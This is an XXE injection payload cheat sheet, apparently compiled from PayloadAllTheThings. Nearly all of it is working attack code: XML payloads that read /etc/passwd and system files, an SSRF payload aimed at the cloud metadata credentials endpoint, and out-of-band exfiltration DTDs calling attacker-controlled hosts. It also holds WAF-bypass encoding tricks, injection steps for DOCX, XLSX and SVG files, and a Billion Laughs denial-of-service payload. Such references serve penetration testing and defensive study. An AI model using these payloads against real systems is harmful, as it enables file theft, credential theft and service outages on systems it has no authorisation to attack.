XML parsers uses 4 methods to detect encoding: - HTTP Content Type: `Content-Type: text/xml; charset=utf-8` - Reading Byte Order Mark (BOM) - Reading first symbols of document - UTF-8 (3C 3F 78 6D) - UTF-16BE (00 3C 00 3F) - UTF-16LE (3C 00 3F 00) - XML declaration: `<?xml version="1.0" encoding="UTF-8"?>` | Encoding | BOM | Example | | | -------- | -------- | ----------------------------------- | ------------ | | UTF-8 | EF BB BF | EF BB BF 3C 3F 78 6D 6C | ...<?xml | | UTF-16BE | FE FF | FE FF 00 3C 00 3F 00 78 00 6D 00 6C | ...<.?.x.m.l | | UTF-16LE | FF FE | FF FE 3C 00 3F 00 78 00 6D 00 6C 00 | ..<.?.x.m.l. | **Example**: We can convert the payload to `UTF-16` using [iconv](https://man7.org/linux/man-pages/man1/iconv.1.html) to bypass some WAF:

```bash
cat utf8exploit.xml | iconv -f UTF-8 -t UTF-16BE > utf16exploit.xml
```

> Source: PayloadAllTheThings

---

## XXE on JSON Endpoints

In the HTTP request try to switch the `Content-Type` from **JSON** to **XML**, | Content Type | Data | | ------------------ | ---------------------------------------------------------------------------------------------- | | `application/json` | `{"search":"name","value":"test"}` | | `application/xml` | `<?xml version="1.0" encoding="UTF-8" ?><root><search>name</search><value>data</value></root>` | - XML documents must contain one root (`<root>`) element that is the parent of all other elements. - The data must be converted to XML too, otherwise the server will respond with an error.

```json
{ "errors":{ "errorMessage":"org.xml.sax.SAXParseException: XML document structures must start and end within the same entity." } }
```

- [NetSPI/Content-Type Converter](https://github.com/NetSPI/Burp-Extensions/releases/tag/1.4)

> Source: PayloadAllTheThings

---

## XXE Inside DOCX file

Format of an Open XML file (inject the payload in any .xml file): - /_rels/.rels - [Content_Types].xml - Default Main Document Part - /word/document.xml - /ppt/presentation.xml - /xl/workbook.xml Then update the file `zip -u xxe.docx [Content_Types].xml` Tool : <https://github.com/BuffaloWill/oxml_xxe>

```xml
DOCX/XLSX/PPTX ODT/ODG/ODP/ODS SVG XML PDF (experimental) JPG (experimental) GIF (experimental)
```

> Source: PayloadAllTheThings

---

## XXE Inside DTD file

Most XXE payloads detailed above require control over both the DTD or `DOCTYPE` block as well as the `xml` file. In rare situations, you may only control the DTD file and won't be able to modify the `xml` file. For example, a MITM. When all you control is the DTD file, and you do not control the `xml` file, XXE may still be possible with this payload.

```xml
<!ENTITY % payload SYSTEM "file:///etc/passwd"> <!ENTITY % param1 '<!ENTITY &#37; external SYSTEM "http://[ATTACKER.DOMAIN.TLD]/x=%payload;">'> %param1; %external;
```

> Source: PayloadAllTheThings

---

## XXE Inside SOAP

```xml
<soap:Body> <foo> <![CDATA[<!DOCTYPE doc [<!ENTITY % dtd SYSTEM "http://10.10.10.10:22/"> %dtd;]><xxx/>]]> </foo> </soap:Body>
```

> Source: PayloadAllTheThings

---

## XXE Inside SVG

```xml <svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="300" version="1.1" height="200"> <image xlink:href="expect://ls" width="200" height="200"></image> </svg> ``` **Classic**: ```xml <?xml version="1.0" standalone="yes"?> <!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/hostname" > ]> <svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" version="1.1"> <text font-size="16" x="0" y="16">&xxe;</text> </svg> ``` **OOB via SVG rasterization**: _xxe.svg_: ```xml <?xml version="1.0" standalone="yes"?> <!DOCTYPE svg [ <!ELEMENT svg ANY > <!ENTITY % sp SYSTEM "http://10.10.10.10:8080/xxe.xml"> %sp; %param1; ]> <svg viewBox="0 0 200 200" version="1.2" xmlns="http://www.w3.org/2000/svg" style="fill:red"> <text x="15" y="100" style="fill:black">XXE via SVG rasterization</text> <rect x="0" y="0" rx="10" ry="10" width="200" height="200" style="fill:pink;opacity:0.7"/> <flowRoot font-size="15"> <flowRegion> <rect x="0" y="0" width="200" height="200" style="fill:red;opacity:0.3"/> </flowRegion> <flowDiv> <flowPara>&exfil;</flowPara> </flowDiv> </flowRoot> </svg> ``` _xxe.xml_: ```xml <!ENTITY % …
```

> Source: PayloadAllTheThings

---

## XXE Inside XLSX file

Structure of the XLSX:

```ps1
$ 7z l xxe.xlsx [...] Date Time Attr Size Compressed Name ------------------- ----- ------------ ------------ ------------------------ 2021-10-17 15:19:00 ..... 578 223 _rels/.rels 2021-10-17 15:19:00 ..... 887 508 xl/workbook.xml 2021-10-17 15:19:00 ..... 4451 643 xl/styles.xml 2021-10-17 15:19:00 ..... 2042 899 xl/worksheets/sheet1.xml 2021-10-17 15:19:00 ..... 549 210 xl/_rels/workbook.xml.rels 2021-10-17 15:19:00 ..... 201 160 xl/sharedStrings.xml 2021-10-17 15:19:00 ..... 731 352 docProps/core.xml 2021-10-17 15:19:00 ..... 410 246 docProps/app.xml 2021-10-17 15:19:00 ..... 1367 345 [Content_Types].xml ------------------- ----- ------------ ------------ ------------------------ 2021-10-17 15:19:00 11216 3586 9 files
```

Extract Excel file: `7z x -oXXE xxe.xlsx` Rebuild Excel file:

```ps1
cd XXE zip -r -u ../xxe.xlsx *
```

Warning: Use `zip -u` (<https://infozip.sourceforge.net/Zip.html>) and not `7z u` / `7za u` (<https://p7zip.sourceforge.net/>) or `7zz` (<https://www.7-zip.org/>) because they won't recompress it the same way and many Excel parsing libraries will fail to recognize it as a valid Excel file. A valid magic byte signature with (`file …

> Source: PayloadAllTheThings

---

## XXE Injection — External Entity to Retrieve Files — Overview

XML External Entity injection occurs when user-supplied XML is parsed by a weakly configured XML parser that allows external entity declarations. An attacker can define a custom entity that references a local file or remote URL, and have its contents reflected back in the application response.

---

## XXE Injection — External Entity to Retrieve Files — Bypass techniques

- Parameter entities: <!ENTITY % xxe SYSTEM 'file:///etc/passwd'>
- Out-of-band channel: external DTD hosted on attacker server
- Error-based: force parse error containing file contents (FileNotFoundException path leaks value)
- CDATA wrapping for files with special chars: <!ENTITY % file SYSTEM 'file:///etc/passwd'> <!ENTITY % wrap '<![CDATA[' %file; ']]>'>
- XInclude: <xi:include parse='text' href='file:///etc/passwd'/> (when DOCTYPE not allowed)
- SVG upload: embed XXE in SVG <text> element, server rasterizes and resolves entities
- Local DTD: reference /usr/share/yelp/dtd/docbookx.dtd and override ISOamso entity

---

## XXE Injection — External Entity to Retrieve Files — Tools

- curl
- burpsuite
- python3
- puppeteer

---

## Description

XXE allows an attacker to interfere with an application's processing of XML input, enabling local file read, SSRF, denial of service, and out-of-band data exfiltration via XML external entity references.

---

## Detection / Recon

Test if the parser resolves new entity declarations:
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY toreplace "3"> ]>
<stockCheck>
    <productId>&toreplace;</productId>
    <storeId>1</storeId>
</stockCheck>
```

Set `Content-Type: application/xml` when sending XML payloads. Entity types:
- General entity `&name;` — used inside XML content
- Parameter entity `%name;` — only inside the DTD

---

## Payloads — Basic — Read Local File

```xml
<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM 'file:///etc/passwd'>]><root>&test;</root>
```

```xml
<?xml version="1.0"?>
<!DOCTYPE data [
<!ELEMENT data (#ANY)>
<!ENTITY file SYSTEM "file:///etc/passwd">
]>
<data>&file;</data>
```

```xml
<!--?xml version="1.0" ?-->
<!DOCTYPE foo [<!ENTITY example SYSTEM "/etc/passwd"> ]>
<data>&example;</data>
```

Windows file read:
```xml
<!DOCTYPE foo [<!ENTITY example SYSTEM "file:///C:/windows/system32/drivers/etc/hosts"> ]>
<data>&example;</data>
```

---

## Payloads — PHP Filter Wrapper (base64 encode file)

```xml
<!--?xml version="1.0" ?-->
<!DOCTYPE replace [<!ENTITY example SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd"> ]>
<data>&example;</data>
```

---

## Payloads — Directory Listing (Java)

```xml
<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE aa[<!ELEMENT bb ANY><!ENTITY xxe SYSTEM "file:///"><root><foo>&xxe;</foo></root>
<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root[<!ENTITY xxe SYSTEM "file:///etc/" >]><root><foo>&xxe;</foo></root>
```

---

## Payloads — XXE → SSRF

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin"> ]>
<stockCheck><productId>&xxe;</productId><storeId>1</storeId></stockCheck>
```

---

## Payloads — Blind XXE — Out-of-Band Basic

```xml
<?xml version="1.0" ?>
<!DOCTYPE root [
<!ENTITY % ext SYSTEM "http://ATTACKER.COM/"> %ext;
]>
<r></r>
```

---

## Payloads — Out-of-Band Data Exfiltration (OOB with DTD)

Host this DTD on your server (`evil.dtd`):
```xml
<!ENTITY % data SYSTEM "file:///etc/passwd">
<!ENTITY % param1 "<!ENTITY exfil SYSTEM 'http://ATTACKER.COM/?%data;'>">
%param1;
```

Payload sent to target:
```xml
<?xml version="1.0" ?>
<!DOCTYPE r [
<!ENTITY % p SYSTEM "http://ATTACKER.COM/evil.dtd">
%p;
]>
<r>&exfil;</r>
```

---

## Payloads — OOB with PHP Filter + DTD

```xml
<?xml version="1.0" ?>
<!DOCTYPE r [
<!ENTITY % data3 SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
<!ENTITY % sp SYSTEM "http://attacker.com/evil.xml">
%sp;
%param3;
]>
<r>&exfil;</r>
```

---

## Payloads — Error-Based XXE (using local DTD)

Linux — trigger error that leaks file content:
```xml
<?xml version="1.0" ?>
<!DOCTYPE message [
  <!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
  <!ENTITY % ISOamso '
    <!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
    <!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexistent/&#x25;file;&#x27;>">
    &#x25;eval;
    &#x25;error;
  '>
  %local_dtd;
]>
<message>any text</message>
```

---

## Payloads — XInclude Attack (when full XML not controllable)

```xml
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
<xi:include parse="text" href="file:///etc/passwd"/></foo>
```

---

## Payloads — Billion Laughs (DoS)

```xml
<?xml version="1.0"?>
<!DOCTYPE lolz [
  <!ENTITY lol "lol">
  <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
  <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
  <!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;">
]>
<lolz>&lol4;</lolz>
```

---

## Payloads — Bypass Techniques

#### Via Character Encoding
```xml
<?xml version="1.0" encoding="UTF-16"?>
```
Try supplying the payload as UTF-16 encoded to bypass filters that only inspect UTF-8.

#### XXE on JSON Endpoints
Change `Content-Type: application/json` to `Content-Type: application/xml` and wrap body in XML.

#### XXE Inside SVG
```xml
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="300" version="1.1" height="200">
  <image xlink:href="file:///etc/hostname"></image>
</svg>
```

#### XXE Inside SOAP
```xml
<soap:Body>
  <foo>
    <![CDATA[<!DOCTYPE doc [<!ENTITY xxe SYSTEM "http://attacker.com">]><data>&xxe;</data>]]>
  </foo>
</soap:Body>
```

#### XXE Inside DOCX/XLSX
Unzip the file, inject into `word/document.xml` or `xl/workbook.xml`, re-zip and upload.

---

## Tools

- **xxeserv** (staaldraad) — mini web + FTP server for XXE OOB
- **XXEinjector** — automatic XXE exploitation tool
- **oxml_xxe** (BuffaloWill) — embed XXE in DOCX/XLSX/PPTX/SVG
- **docem** (whitel1st) — embed XXE payloads in office docs
- **Burp Collaborator** — OOB interaction capture
